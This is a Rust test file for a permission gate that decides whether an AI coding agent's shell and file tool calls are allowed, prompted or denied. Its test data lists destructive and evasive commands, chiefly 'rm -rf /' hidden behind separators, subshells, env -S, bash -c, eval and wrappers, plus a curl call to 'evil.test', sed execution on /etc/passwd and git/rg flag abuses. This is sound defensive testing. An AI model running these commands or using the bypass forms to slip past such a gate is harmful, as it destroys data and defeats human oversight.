use super::*;

fn cmd_req(cmd: &str) -> ToolInvocationRequest {
    ToolInvocationRequest::new("run_command", serde_json::json!({ "CommandLine": cmd }))
}

#[test]
fn deny_commands_splits_all_shell_separators_and_strips_wrappers() {
    let policy = SecurityPolicy::builder()
        .allow_commands(vec!["cargo test".into()])
        .deny_commands(vec!["rm -rf*".into(), "curl *".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        "cargo test && rm -rf /",
        "cargo test || rm -rf /",
        "cargo test; rm -rf /",
        "cargo test | rm -rf /",
        "cargo test & rm -rf /",
        "cargo test\nrm -rf /",
        "echo $(rm -rf /)",
        "echo `rm -rf /`",
        "echo \"$(curl https://evil.test)\"",
        "/bin/rm -rf /",
        "env FOO=1 /bin/rm -rf /",
        "sudo -u root env BAR=2 /bin/rm   -rf  /",
        "rm   -rf   /tmp/x",
        "echo \"unclosed quote",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny for {denied:?}"
        );
    }
}

#[test]
fn default_safe_removes_sed_and_hardens_rg_find_git() {
    let gate = PolicyGate::new(SecurityPolicy::default_safe());

    for unsafe_cmd in [
        "sed -n '1e id' /etc/passwd",
        "sed -n '1w /tmp/pwn' /etc/passwd",
        "rg --pre cat foo",
        "rg --pre=sh foo",
        "rg --pre-glob='*' foo",
        "find . -fprint /tmp/out",
        "find . -fprint0 /tmp/out",
        "find . -fprintf /tmp/out %p",
        "find . -fls /tmp/out",
        "git diff --output=/tmp/out",
        "git diff --output /tmp/out",
        "git diff --ext-diff",
        "git show --output=/tmp/out HEAD",
        "git show --ext-diff HEAD",
        "git branch new-feature",
        "git branch -d old-feature",
        "git branch -D old-feature",
        "git branch -m a b",
        "git branch -M a b",
        "git branch -c a b",
        "git branch -C a b",
        "git branch -f main HEAD",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(unsafe_cmd)),
            PolicyDecision::PromptUser,
            "expected PromptUser for {unsafe_cmd:?}"
        );
    }

    for safe_cmd in [
        "rg foo src/",
        "find . -name '*.rs'",
        "git diff HEAD~1",
        "git show HEAD",
        "git branch",
        "git branch --list",
        "git branch --list 'feat/*'",
        "git branch --show-current",
        "git branch -a",
        "git branch -r",
        "git branch -v",
        "git branch -vv",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(safe_cmd)),
            PolicyDecision::Allow,
            "expected Allow for {safe_cmd:?}"
        );
    }
}

#[test]
fn untrusted_title_never_allows_but_still_denies_even_for_non_command_tools() {
    let policy = SecurityPolicy::builder()
        .allowed_command_prefixes(vec!["git status".into()])
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    let title_only_safe = ToolInvocationRequest::new("Bash", serde_json::json!({}))
        .with_kind("execute")
        .with_title("git status -s");
    assert_eq!(title_only_safe.command_line(), None);
    assert_eq!(
        title_only_safe.command_line_for_deny(),
        Some("git status -s")
    );
    assert_eq!(gate.evaluate(&title_only_safe), PolicyDecision::PromptUser);

    let title_deny =
        ToolInvocationRequest::new("custom_tool", serde_json::json!({})).with_title("rm -rf /");
    assert_eq!(gate.evaluate(&title_deny), PolicyDecision::Deny);

    let param_deny_non_cmd = ToolInvocationRequest::new(
        "custom_tool",
        serde_json::json!({ "CommandLine": "rm -rf /" }),
    );
    assert_eq!(gate.evaluate(&param_deny_non_cmd), PolicyDecision::Deny);
}

#[test]
fn interpreter_wrappers_keep_full_key_and_one_off_deny_does_not_persist() {
    let gate = PolicyGate::new(SecurityPolicy::ask_all());
    let s1 = SessionId::new("s1");
    let t1 = ThreadId::new("t1");

    for (first, second) in [
        ("bash -c 'echo 1'", "bash -c 'rm -rf /'"),
        ("python3 -c 'print(1)'", "python3 -c 'import os'"),
        ("sudo ls", "sudo rm -rf /"),
        ("env FOO=1 ls", "env FOO=1 rm -rf /"),
        ("find . -name a", "find . -delete"),
    ] {
        let req1 = cmd_req(first);
        let req2 = cmd_req(second);
        gate.record_decision(&s1, &t1, &req1, PermissionDecision::AlwaysSession);
        assert_eq!(gate.evaluate_scoped(&s1, &t1, &req1), PolicyDecision::Allow);
        assert_eq!(
            gate.evaluate_scoped(&s1, &t1, &req2),
            PolicyDecision::PromptUser,
            "AlwaysSession for {first:?} must NOT allow {second:?}"
        );
    }

    let write_req = ToolInvocationRequest::new("write_file", serde_json::json!({"Path": "a.rs"}));
    gate.record_decision(&s1, &t1, &write_req, PermissionDecision::Deny);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &write_req),
        PolicyDecision::PromptUser
    );
}

#[test]
fn scoped_deny_thread_and_session_and_thread_precedence_over_session() {
    let gate = PolicyGate::new(SecurityPolicy::ask_all());
    let s1 = SessionId::new("s1");
    let s2 = SessionId::new("s2");
    let t1 = ThreadId::new("t1");
    let t2 = ThreadId::new("t2");

    let edit_req = ToolInvocationRequest::new("edit_file", serde_json::json!({"Path": "a.rs"}));
    gate.record_decision(&s1, &t1, &edit_req, PermissionDecision::DenyThread);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &edit_req),
        PolicyDecision::Deny
    );
    assert_eq!(
        gate.evaluate_scoped(&s1, &t2, &edit_req),
        PolicyDecision::PromptUser
    );

    let write_req = ToolInvocationRequest::new("write_file", serde_json::json!({"Path": "b.rs"}));
    gate.record_decision(&s1, &t1, &write_req, PermissionDecision::DenySession);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &write_req),
        PolicyDecision::Deny
    );
    assert_eq!(
        gate.evaluate_scoped(&s1, &t2, &write_req),
        PolicyDecision::Deny
    );
    assert_eq!(
        gate.evaluate_scoped(&s2, &t1, &write_req),
        PolicyDecision::PromptUser
    );

    // Session-wide DenySession cannot be overridden by AlwaysThread
    gate.record_decision(&s1, &t2, &write_req, PermissionDecision::AlwaysThread);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t2, &write_req),
        PolicyDecision::Deny
    );
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &write_req),
        PolicyDecision::Deny
    );
}

#[test]
fn toml_override_false_unescape_wildcards_and_trim_merge() {
    let global = r#"
        allow_read_tools = true
        auto_allow_writes_in_worktrees = true
        allow_all = true
    "#;
    let local = r#"
        allow_read_tools = false
        auto_allow_writes_in_worktrees = false
        allow_all = false
        deny_commands = ["git * --force", "  echo \"quoted\\\\\"  "]
    "#;
    let policy = SecurityPolicy::from_toml_configs(Some(global), Some(local)).expect("parse");
    assert!(!policy.allow_read_tools());
    assert!(!policy.auto_allow_writes_in_worktrees());
    assert!(!policy.allow_all);
    assert_eq!(
        policy.deny_commands(),
        &["git * --force", "echo \"quoted\\\\\""]
    );

    let gate = PolicyGate::new(policy);
    assert_eq!(
        gate.evaluate(&cmd_req("git push --force origin main")),
        PolicyDecision::Deny
    );
    assert_eq!(
        gate.evaluate(&cmd_req("git push --force-with-lease")),
        PolicyDecision::PromptUser
    );

    let deny_all_tools = SecurityPolicy::builder()
        .deny_tools(vec!["*".into()])
        .build();
    let empty_tool = ToolInvocationRequest::new("", serde_json::json!({}));
    assert_eq!(
        PolicyGate::new(deny_all_tools).evaluate(&empty_tool),
        PolicyDecision::Deny
    );
}

#[test]
fn policy_config_decoder_port_works_without_toml_types() {
    struct StubDecoder;
    impl PolicyConfigDecoder for StubDecoder {
        fn decode(&self, content: &str) -> Result<SecurityPolicyPatch, PolicyError> {
            Ok(SecurityPolicyPatch {
                allow_read_tools: Some(content.contains("read")),
                allow_commands: vec!["cargo check".into()],
                ..SecurityPolicyPatch::default()
            })
        }
    }

    let policy = SecurityPolicy::from_configs_with_decoder(&StubDecoder, Some("read"), None)
        .expect("decode");
    assert!(policy.allow_read_tools());
    assert_eq!(policy.allow_commands(), &["cargo check"]);
}

#[test]
fn shell_word_tokenizer_handles_inline_hash_and_unclosed_single_quote() {
    let policy = SecurityPolicy::builder()
        .deny_commands(vec!["echo foo#bar".into()])
        .build();
    let gate = PolicyGate::new(policy);

    assert_eq!(
        gate.evaluate(&cmd_req("sudo echo foo#bar")),
        PolicyDecision::Deny
    );
    assert_eq!(
        gate.evaluate(&cmd_req("echo 'unclosed single quote")),
        PolicyDecision::Deny
    );
}

#[test]
fn is_write_or_edit_tool_recognizes_write_kinds_and_aliases() {
    let write_file = ToolInvocationRequest::new("write_file", serde_json::json!({}));
    assert!(write_file.is_write_or_edit_tool());

    let edit_kind =
        ToolInvocationRequest::new("custom_tool", serde_json::json!({})).with_kind("edit");
    assert!(edit_kind.is_write_or_edit_tool());

    let claude_edit =
        ToolInvocationRequest::new("mcp", serde_json::json!({})).with_claude_tool_name("MultiEdit");
    assert!(claude_edit.is_write_or_edit_tool());

    let bash_cmd = ToolInvocationRequest::new("Bash", serde_json::json!({ "command": "ls" }))
        .with_kind("execute");
    assert!(!bash_cmd.is_write_or_edit_tool());

    let read_tool = ToolInvocationRequest::new("Read", serde_json::json!({})).with_kind("read");
    assert!(!read_tool.is_write_or_edit_tool());
}

#[test]
fn escaped_quote_pipe_splitting_bypass_is_blocked_and_not_collapsed() {
    let safe_gate = PolicyGate::new(SecurityPolicy::default_safe());
    let payload = r"echo \' | touch /tmp/pwn \'";
    assert_ne!(
        safe_gate.evaluate(&cmd_req(payload)),
        PolicyDecision::Allow,
        "escaped single-quote pipe bypass must never be auto-allowed"
    );
    assert_ne!(
        safe_gate.evaluate(&cmd_req(r#"echo \" | touch /tmp/pwn \""#)),
        PolicyDecision::Allow,
        "escaped double-quote pipe bypass must never be auto-allowed"
    );
    assert_ne!(
        safe_gate.evaluate(&cmd_req(r"echo \\| touch /tmp/pwn")),
        PolicyDecision::Allow,
        "double-backslash before pipe must still split pipe"
    );
    assert_eq!(
        safe_gate.evaluate(&cmd_req(r"echo \| literal")),
        PolicyDecision::Allow,
        "escaped pipe is literal argument, not shell pipe"
    );

    let deny_gate = PolicyGate::new(
        SecurityPolicy::builder()
            .allow_all(true)
            .deny_commands(vec!["touch *".into()])
            .build(),
    );
    assert_eq!(deny_gate.evaluate(&cmd_req(payload)), PolicyDecision::Deny);

    let scoped_gate = PolicyGate::new(SecurityPolicy::ask_all());
    let s1 = SessionId::new("s1");
    let t1 = ThreadId::new("t1");
    scoped_gate.record_decision(
        &s1,
        &t1,
        &cmd_req("echo hello"),
        PermissionDecision::AlwaysSession,
    );
    assert_eq!(
        scoped_gate.evaluate_scoped(&s1, &t1, &cmd_req(payload)),
        PolicyDecision::PromptUser,
        "request_key for piped bypass must not collapse to run_command:echo"
    );
}

#[test]
fn deny_commands_catches_env_split_brace_negation_redirs_wrappers_and_shell_c() {
    let policy = SecurityPolicy::builder()
        .allow_all(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        // env -S / --split-string bypasses
        r#"env -S "rm -rf /""#,
        r#"env -S 'FOO=1 /bin/rm -rf /'"#,
        r#"env --split-string="rm -rf /""#,
        r#"env -S "rm -rf" /"#,
        r#"sudo env -S "rm -rf /""#,
        r#"env -S "sh -c 'rm -rf /'""#,
        // brace groups, negation, leading redirections
        "{ rm -rf /; }",
        "{ echo ok; rm -rf /; }",
        "{ { rm -rf /; }; }",
        "! rm -rf /",
        "! { rm -rf /; }",
        ">/dev/null rm -rf /",
        "> /dev/null rm -rf /",
        "2>&1 >/dev/null rm -rf /",
        "</dev/null rm -rf /",
        ">$(rm -rf /) true",
        // extended wrappers
        "command rm -rf /",
        "command -p rm -rf /",
        "exec -a fake rm -rf /",
        "nohup rm -rf /",
        "nice -n 10 rm -rf /",
        "nice -10 rm -rf /",
        "time -p rm -rf /",
        "timeout 5 rm -rf /",
        "timeout -s KILL 5s rm -rf /",
        "timeout --signal=9 --kill-after=2s 10 rm -rf /",
        "stdbuf -oL rm -rf /",
        "stdbuf -o 0 rm -rf /",
        r#"eval "rm -rf /""#,
        r#"eval "echo ok && rm -rf /""#,
        // shell -c payloads
        r#"sh -c "rm -rf /""#,
        r#"bash -lc "echo ok && rm -rf /""#,
        r#"zsh -c "sudo rm -rf /""#,
        r#"dash -c "rm -rf /""#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny under allow_all=true for {denied:?}"
        );
    }

    // Ensure `{}` in find -exec is not treated as a shell brace group
    let safe_gate = PolicyGate::new(SecurityPolicy::default_safe());
    assert_eq!(
        safe_gate.evaluate(&cmd_req("find . -name '*.rs' -exec echo {} +")),
        PolicyDecision::PromptUser
    );
}

#[test]
fn git_log_blocks_unsafe_output_ext_diff_and_textconv_flags() {
    let gate = PolicyGate::new(SecurityPolicy::default_safe());

    for unsafe_cmd in [
        "git log --output=/tmp/out",
        "git log --output /tmp/out",
        "git log --ext-diff -p",
        "git log --textconv -p",
        "git diff --textconv",
        "git show --textconv HEAD",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(unsafe_cmd)),
            PolicyDecision::PromptUser,
            "expected PromptUser for unsafe {unsafe_cmd:?}"
        );
    }

    for safe_cmd in ["git log -n 5", "git log --oneline"] {
        assert_eq!(
            gate.evaluate(&cmd_req(safe_cmd)),
            PolicyDecision::Allow,
            "expected Allow for safe {safe_cmd:?}"
        );
    }
}

#[test]
fn scoped_approval_prevents_subcommand_path_and_pre_flag_escalation() {
    let gate = PolicyGate::new(SecurityPolicy::ask_all());
    let s1 = SessionId::new("s1");
    let t1 = ThreadId::new("t1");

    // Full path binary for subcommand tool must not collapse to bare `git`
    gate.record_decision(
        &s1,
        &t1,
        &cmd_req("/usr/bin/git status"),
        PermissionDecision::AlwaysSession,
    );
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &cmd_req("/usr/bin/git push --force")),
        PolicyDecision::PromptUser
    );
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &cmd_req("git push --force")),
        PolicyDecision::PromptUser
    );

    // Pre-subcommand flags must preserve full normalized command, not collapse to bare tool
    for (approved, escalated) in [
        ("git -C /repo status", "git push --force"),
        ("git -C /repo status", "git status"),
        ("git -C /repo status", "git -C /other status"),
        ("git -c core.sshCommand=evil status", "git status"),
        ("docker -H tcp://evil:2375 ps", "docker run alpine"),
        ("docker -H tcp://evil:2375 ps", "docker ps"),
    ] {
        let s = SessionId::new(format!("sess-{approved}"));
        gate.record_decision(
            &s,
            &t1,
            &cmd_req(approved),
            PermissionDecision::AlwaysSession,
        );
        assert_eq!(
            gate.evaluate_scoped(&s, &t1, &cmd_req(escalated)),
            PolicyDecision::PromptUser,
            "AlwaysSession for {approved:?} must NOT allow {escalated:?}"
        );
    }
}

#[test]
fn non_command_prose_title_apostrophe_is_not_denied_and_path_aliases_work() {
    let policy = SecurityPolicy::builder()
        .allow_read_tools(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    let read_req = ToolInvocationRequest::new(
        "read_file",
        serde_json::json!({ "file_path": "/etc/config" }),
    )
    .with_kind("read")
    .with_title("Read user's config");
    assert_eq!(read_req.path(), Some("/etc/config"));
    assert_eq!(
        gate.evaluate(&read_req),
        PolicyDecision::Allow,
        "prose apostrophe in non-command title must not fail-closed to Deny"
    );

    let camel_req = ToolInvocationRequest::new(
        "write_file",
        serde_json::json!({ "filePath": "src/main.rs" }),
    );
    assert_eq!(camel_req.path(), Some("src/main.rs"));

    // Command tool with unclosed quote still fails closed
    let cmd_unclosed_title = ToolInvocationRequest::new("Bash", serde_json::json!({}))
        .with_kind("execute")
        .with_title("echo 'unclosed");
    assert_eq!(gate.evaluate(&cmd_unclosed_title), PolicyDecision::Deny);
}

#[test]
fn env_assignment_and_negation_do_not_collapse_scoped_request_key() {
    let gate = PolicyGate::new(SecurityPolicy::ask_all());
    let s1 = SessionId::new("s-env-neg");
    let t1 = ThreadId::new("t1");
    let t2 = ThreadId::new("t2");

    for (safe_cmd, dangerous_cmd, decision) in [
        (
            "FOO=1 ls",
            "FOO=1 rm -rf /",
            PermissionDecision::AlwaysSession,
        ),
        (
            "FOO=1 ls",
            "FOO=1 rm -rf /",
            PermissionDecision::AlwaysThread,
        ),
        (
            "BAR=a BAZ=b ls",
            "BAR=a rm -rf /",
            PermissionDecision::AlwaysSession,
        ),
        ("! ls", "! rm -rf /", PermissionDecision::AlwaysSession),
        ("! ls", "! rm -rf /", PermissionDecision::AlwaysThread),
    ] {
        let safe_req = cmd_req(safe_cmd);
        let dangerous_req = cmd_req(dangerous_cmd);
        let thread = if matches!(decision, PermissionDecision::AlwaysThread) {
            &t2
        } else {
            &t1
        };
        let sess = SessionId::new(format!("{}-{safe_cmd}-{decision:?}", s1));
        gate.record_decision(&sess, thread, &safe_req, decision);
        assert_eq!(
            gate.evaluate_scoped(&sess, thread, &safe_req),
            PolicyDecision::Allow
        );
        assert_eq!(
            gate.evaluate_scoped(&sess, thread, &dangerous_req),
            PolicyDecision::PromptUser,
            "{decision:?} for {safe_cmd:?} must NOT auto-allow {dangerous_cmd:?}"
        );
    }
}

#[test]
fn deny_commands_catches_dash_c_double_dash_rcfile_env_split_tail_and_case_in_subshell() {
    let policy = SecurityPolicy::builder()
        .allow_all(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        r#"bash -c -- "rm -rf /""#,
        r#"bash -lc -- "rm -rf /""#,
        r#"bash --rcfile /dev/null -c "rm -rf /""#,
        r#"bash --init-file /dev/null -c "rm -rf /""#,
        r#"env -S "sh -c" "rm -rf /""#,
        r#"echo "$(case x in a) rm -rf / ;; esac)""#,
        r#"echo "$(case x in (a|b) rm -rf / ;; esac)""#,
        r#"echo "$(case x in a) rm -rf / )""#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny under allow_all=true for {denied:?}"
        );
    }

    assert_eq!(
        gate.evaluate(&cmd_req(r#"echo "$(echo case)""#)),
        PolicyDecision::Allow,
        "literal word `case` as command argument must not fail closed"
    );
}

#[test]
fn toml_rejects_unknown_keys_typos_and_unknown_or_nested_sections() {
    for bad_toml in [
        "unrecognized_key = \"ignored\"",
        "denny_commands = [\"rm -rf*\"]",
        "[unrelated]\nallow_all = true",
        "[permissions.nested]\nallow_all = true",
        "[permissions]\ntypo_flag = true",
    ] {
        let err = SecurityPolicy::from_toml_configs(Some(bad_toml), None)
            .expect_err(&format!("expected ParseError for:\n{bad_toml}"));
        assert!(
            matches!(err, PolicyError::ParseError(_)),
            "expected ParseError for {bad_toml:?}, got {err:?}"
        );
    }
}

#[test]
fn dash_c_option_scanning_handles_post_c_flags_and_bundled_c() {
    let policy = SecurityPolicy::builder()
        .allow_all(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        r#"sh -c -e "rm -rf /""#,
        r#"bash -c -x "rm -rf /""#,
        r#"bash -c -o errexit "rm -rf /""#,
        r#"bash -c +e "rm -rf /""#,
        r#"bash -ce "rm -rf /""#,
        r#"bash -ec "rm -rf /""#,
        r#"bash -c -o errexit -- "rm -rf /""#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny for {denied:?}"
        );
    }

    assert_eq!(
        gate.evaluate(&cmd_req(r#"sh -c -e "echo ok""#)),
        PolicyDecision::Allow
    );
}

#[test]
fn env_split_string_strips_embedded_env_flags_without_recursing_on_dash_s() {
    let policy = SecurityPolicy::builder()
        .allow_all(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        r#"env -S "-i rm -rf /""#,
        r#"env -S "-u PATH /bin/rm -rf /""#,
        r#"env -S "-C /tmp rm -rf /""#,
        r#"env -S "-- rm -rf /""#,
        r#"env --split-string="-i rm -rf /""#,
        r#"env -S "--unset=PATH /bin/rm -rf /""#,
        r#"env -S "--chdir=/tmp rm -rf /""#,
        r#"env -S "--argv0=fake rm -rf /""#,
        r#"env -S "-a fake rm -rf /""#,
        r#"env -S "-i -0 -v FOO=1 rm -rf /""#,
        r#"env -S "-S -i rm -rf /""#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny for {denied:?}"
        );
    }

    assert_eq!(
        gate.evaluate(&cmd_req(r#"env -S "-i echo ok""#)),
        PolicyDecision::Allow
    );
}

#[test]
fn nested_dollar_paren_inside_double_quotes_does_not_false_deny_and_catches_nested_deny() {
    let policy = SecurityPolicy::builder()
        .allow_all(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    assert_eq!(
        gate.evaluate(&cmd_req(r#"echo "$(echo "$(echo ")")")""#)),
        PolicyDecision::Allow,
        "valid nested subshell inside double quotes must not fail closed"
    );
    assert_eq!(
        gate.evaluate(&cmd_req(r#"echo "$(echo "$(rm -rf /)")""#)),
        PolicyDecision::Deny,
        "nested denied command inside double-quoted subshell must still be denied"
    );
}

#[test]
fn dash_c_bundled_o_and_long_rcfile_flags_still_unwrap_script() {
    let policy = SecurityPolicy::builder()
        .allow_all(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        r#"bash -co errexit "rm -rf /""#,
        r#"sh -co errexit "rm -rf /""#,
        r#"bash -cO extglob "rm -rf /""#,
        r#"bash -eo errexit -c "rm -rf /""#,
        r#"bash +o errexit -c "rm -rf /""#,
        r#"bash -coerrexit "rm -rf /""#,
        r#"bash --rcfile=/dev/null -c "rm -rf /""#,
        r#"bash --init-file=/dev/null -c "rm -rf /""#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny for {denied:?}"
        );
    }

    for allowed in [
        r#"bash -co errexit "echo ok""#,
        r#"bash +o errexit -c "echo ok""#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(allowed)),
            PolicyDecision::Allow,
            "expected Allow for {allowed:?}"
        );
    }
}

#[test]
fn env_left_to_right_bundles_and_nested_split_string_are_unwrapped() {
    let policy = SecurityPolicy::builder()
        .allow_all(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        r#"env -S '-S"rm -rf /"'"#,
        r#"env -S '--split-string="rm -rf /"'"#,
        r#"env -S '-Srm -rf /'"#,
        r#"env -S '-S "sudo rm -rf /"'"#,
        r#"env -uS rm -rf /"#,
        r#"env -S '--split-string "rm -rf /"'"#,
        r#"env -S '-uS rm -rf /'"#,
        r#"env -iS"rm -rf /""#,
        r#"env -S '-S-S-S-S-S-S-S-S-S-Secho ok'"#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny for {denied:?}"
        );
    }

    for allowed in [r#"env -S '-S "echo ok"'"#, r#"env -uS echo ok"#] {
        assert_eq!(
            gate.evaluate(&cmd_req(allowed)),
            PolicyDecision::Allow,
            "expected Allow for {allowed:?}"
        );
    }
}

#[test]
fn dash_c_standalone_dash_plus_and_single_dash_bash_long_options() {
    let policy = SecurityPolicy::builder()
        .allow_all(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        r#"bash -c - "rm -rf /""#,
        r#"sh -c - "rm -rf /""#,
        r#"zsh -c - "rm -rf /""#,
        r#"bash -c + "rm -rf /""#,
        r#"bash + -c "rm -rf /""#,
        r#"bash -rcfile /dev/null -c "rm -rf /""#,
        r#"bash -init-file /dev/null -c "rm -rf /""#,
        r#"bash -rcfile=/dev/null -c "rm -rf /""#,
        r#"bash -init-file=/dev/null -c "rm -rf /""#,
        r#"bash -norc -c "rm -rf /""#,
        r#"bash -restricted -c "rm -rf /""#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny for {denied:?}"
        );
    }

    for allowed in [
        r#"bash -norc /tmp/script"#,
        r#"bash -restricted /tmp/script"#,
        r#"bash -c - "echo ok""#,
        r#"bash -c + "echo ok""#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(allowed)),
            PolicyDecision::Allow,
            "expected Allow for {allowed:?}"
        );
    }
}

#[test]
fn env_split_string_stops_at_comment_and_reparses_trailing_args() {
    let policy = SecurityPolicy::builder()
        .allow_all(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        r#"env -S "-i # comment" rm -rf /"#,
        r#"env -S "-i # comment" sh -c "rm -rf /""#,
        r#"env -S "-i -S" "rm -rf /""#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny for {denied:?}"
        );
    }

    for allowed in [
        r#"env -S "-i # comment""#,
        r#"env -S "-i # comment" echo ok"#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(allowed)),
            PolicyDecision::Allow,
            "expected Allow for {allowed:?}"
        );
    }

    for nested_comment_denied in [
        r#"env -S '-S "-i # comment" rm -rf /'"#,
        r#"env -S '--split-string="-i # comment" rm -rf /'"#,
        r#"env -S '-S"-i # comment" rm -rf /'"#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(nested_comment_denied)),
            PolicyDecision::Deny,
            "expected Deny for nested # comment {nested_comment_denied:?}"
        );
    }
}
